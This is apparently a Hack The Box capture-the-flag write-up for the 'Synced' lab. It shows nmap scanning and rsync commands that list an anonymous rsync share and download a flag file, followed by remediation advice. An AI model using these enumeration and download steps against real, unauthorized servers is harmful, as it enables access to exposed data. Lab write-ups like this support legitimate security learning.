# Synced — Writeup

> **Platform:** Hack The Box (Starting Point) **Difficulty:** Very Easy **OS:** Linux **Status:** Starting Point

---

## Summary

The target was running an Rsync daemon with an anonymous, unauthenticated share. Listing the share exposed a `flag.txt` file, which could be downloaded directly with no credentials.

---

## 1. Enumeration / Recon

The initial Nmap scan reported the host as down:

```bash
nmap -sV -sC 10.129.7.95
# Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
```

The host was blocking ICMP ping, so I re-ran the scan with `-Pn` to skip host discovery:

```bash
nmap -sV -sC -Pn 10.129.7.95
```

**Findings:**

- Port 873 — rsync (protocol version 31)

---

## 2. Enumerating the Rsync Share

Rsync on port 873 can expose "modules" (shares). I listed the available shares using the `--list-only` option and the `rsync://` URL format:

```bash
rsync --list-only rsync://10.129.7.95/
```

**Finding:** one share was exposed:

```
public          Anonymous Share
```

"Anonymous Share" indicates no authentication is required. I then listed the contents of the `public` share:

```bash
rsync --list-only rsync://<target-ip>/public
```

**Finding:** a `flag.txt` file was present inside the share.

---

## 3. Exploitation

Since the share allowed anonymous access, I downloaded the flag file directly to my machine (the `.` means "save to the current directory"):

```bash
rsync rsync://10.129.7.95/public/flag.txt .
```

Then read it locally:

```bash
cat flag.txt
```

The flag was returned successfully.

---

## 4. Impact

The Rsync daemon was exposed to the network with an anonymous, read-accessible share. Any unauthenticated attacker could list and download files from it with no credentials. In a real environment this could leak sensitive files, backups, source code, or configuration data, and serve as a foothold for further compromise.

---

## 5. Remediation

- **Require authentication** on Rsync modules (`auth users` and a `secrets file` in `rsyncd.conf`); never leave shares anonymous.
- **Restrict access** to port 873 with a firewall / allowlist, or avoid exposing Rsync to untrusted networks.
- Store only non-sensitive data in any share that must remain accessible.
- Consider tunneling Rsync over SSH instead of running the standalone daemon.

---

## 6. Lessons Learned / Tools Used

- **Service → tool:** Rsync (port 873) → the `rsync` command.
- **`-Pn`** — when Nmap says "host seems down," the box is often just blocking ping; `-Pn` skips host discovery and scans anyway.
- **Rsync syntax:** use the `rsync://<ip>/` URL (or `<ip>::`) to talk to the daemon — `<ip>:873` is read as a file path, not the server.
- **`--list-only`** lists shares/files without downloading; drop it to actually copy a file.
- Downloading to `.` puts the file on *my* machine, so `cat` works locally.
